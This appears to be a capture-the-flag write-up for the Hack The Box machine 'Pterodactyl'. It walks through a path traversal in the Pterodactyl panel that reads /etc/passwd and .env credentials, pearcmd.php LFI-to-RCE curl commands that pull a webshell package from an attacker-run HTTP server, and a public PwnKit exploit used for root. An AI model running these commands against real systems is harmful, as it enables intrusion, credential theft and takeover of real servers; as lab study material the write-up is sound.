# Pterodactyl

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-530CDCAF6DCA2A01`
> Repository: momenbasel/htb-writeups
> Original path: machines/insane/Pterodactyl/README.md
> Source: https://github.com/momenbasel/htb-writeups/blob/a3a1efa73e3a935bc423941ac622fde48475b6c6/machines/insane/Pterodactyl/README.md
> License: MIT
> Validation: unverified
> Verification: imported
> Category: miscellaneous

**Category:** `miscellaneous`
**Subcategory:** `general`
**Platform:** Hack The Box
**Difficulty:** insane

## Description

Pterodactyl targets the Pterodactyl game-server management panel running on openSUSE. The chain is: 1. Directory traversal in the Pterodactyl panel (CVE-2025-49132) for arbitrary file read / panel takeover 2. PEAR pearcmd.php LFI-to-RCE technique - register-argc-argv allowed in php.ini -> pearcmd.php argument-injection produces a webshell 3. PAM / Polkit privilege escalation chain for root openSUSE's path conventions and PAM stack differ from Debian/Ubuntu, complicating off-the-shelf techniques.

## Concept

Pterodactyl targets the Pterodactyl game-server management panel running on openSUSE. The chain is: 1. Directory traversal in the Pterodactyl panel (CVE-2025-49132) for arbitrary file read / panel takeover 2. PEAR pearcmd.php LFI-to-RCE technique - register-argc-argv allowed in php.ini -> pearcmd.php argument-injection produces a webshell 3. PAM / Polkit privilege escalation chain for root openSUSE's path conventions and PAM stack differ from Debian/Ubuntu, complicating off-the-shelf techniques.

## Objective

Reproduce the documented solution for Pterodactyl and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently executed. Static parse check: 5/5 snippets parsed; none executed.

## Indicators

- CVE-2025-49132 - Pterodactyl panel path traversal in file management endpoint
- PEAR pearcmd.php LFI -> RCE (requires register_argc_argv = On and PEAR installed)
- php.ini register_argc_argv enables argv to be read from URL query string
- pearcmd.php install --installroot=/path/to/webroot package.tgz writes attacker-controlled package.tgz content into webroot
- PAM stack abuse on openSUSE (/etc/pam.d/)
- Polkit/pkexec known CVEs (CVE-2021-4034 PwnKit, CVE-2025-XXX per Pterodactyl patch state)

## Tools

nmap, curl, python, file, git

## Phases

### recon: 1. Recon

Identify Pterodactyl version on /api/application or page metadata.

```bash
nmap -p- --min-rate=10000 -sV -sC pterodactyl.htb
# 22  ssh
# 443 https -> Pterodactyl Panel
```

### analysis: 2. CVE-2025-49132 - Panel Path Traversal

Use traversal to read panel .env and recover APP_KEY, DB creds, and mail SMTP credentials.

```bash
curl -sk "https://pterodactyl.htb/api/client/servers//files/contents?file=../../../../../../etc/passwd" \
  -H "Authorization: Bearer "
```

### exploitation: 3. PEAR pearcmd.php LFI-to-RCE

register_argc_argv = On in php.ini means PHP populates $argv from the query string. When pearcmd.php is reachable via LFI, parameters become CLI args: Browse to written webshell -> RCE as nginx/pterodactyl user.

```bash
# Upload a malicious .tgz via attacker HTTP server containing a PHP webshell
python3 -m http.server 80

# Trigger LFI -> pearcmd.php with install command
curl -sk "https://pterodactyl.htb/?+config-create+/&file=/usr/share/pear/pearcmd.php&+install+-R+/var/www/html+http://{target_ip}/pwn.tgz"

# Or argv-injection variant:
curl -sk "https://pterodactyl.htb/index.php?+install+-R+/var/www/html+http://{target_ip}/pwn.tgz&file=/usr/share/pear/pearcmd.php"
```

### analysis: 5. Root via PAM / Polkit

Enumerate openSUSE specifics: PwnKit: If PwnKit is patched, look for polkit rules (/etc/polkit-1/rules.d/) granting wheel-group org.freedesktop.systemd1.manage-units or similar, then start a malicious systemd user-service.

```bash
ls -la /etc/pam.d/
cat /etc/pam.d/common-auth-pc
# Look for misconfigured "auth sufficient pam_listfile.so" or world-writable conf
pkexec --version
# 0.120 -> PwnKit CVE-2021-4034 if unpatched
```

### analysis: 5. Root via PAM / Polkit (command 2)

Enumerate openSUSE specifics: PwnKit: If PwnKit is patched, look for polkit rules (/etc/polkit-1/rules.d/) granting wheel-group org.freedesktop.systemd1.manage-units or similar, then start a malicious systemd user-service.

```bash
git clone https://github.com/berdav/CVE-2021-4034 && cd CVE-2021-4034
make && ./cve-2021-4034
# euid=0
```

## Lessons Learned

- register_argc_argv = On + reachable pearcmd.php = guaranteed RCE primitive. This is a 2018-era trick still landing on 2026 Insane boxes.
- Pterodactyl is widely deployed for game-server hosting; its file-management endpoints are a high-value target.
- openSUSE breaks assumptions: Polkit, PAM, default paths all differ from Debian/Ubuntu. Always read /etc/os-release first.
- PwnKit (CVE-2021-4034) remains one of the most reliable Linux LPEs in 2026 due to slow patching cadence on niche distros.

## Source

- Repository: `momenbasel/htb-writeups`
- Path: `machines/insane/Pterodactyl/README.md`
- Commit: `a3a1efa73e3a935bc423941ac622fde48475b6c6`
- URL: https://github.com/momenbasel/htb-writeups/blob/a3a1efa73e3a935bc423941ac622fde48475b6c6/machines/insane/Pterodactyl/README.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
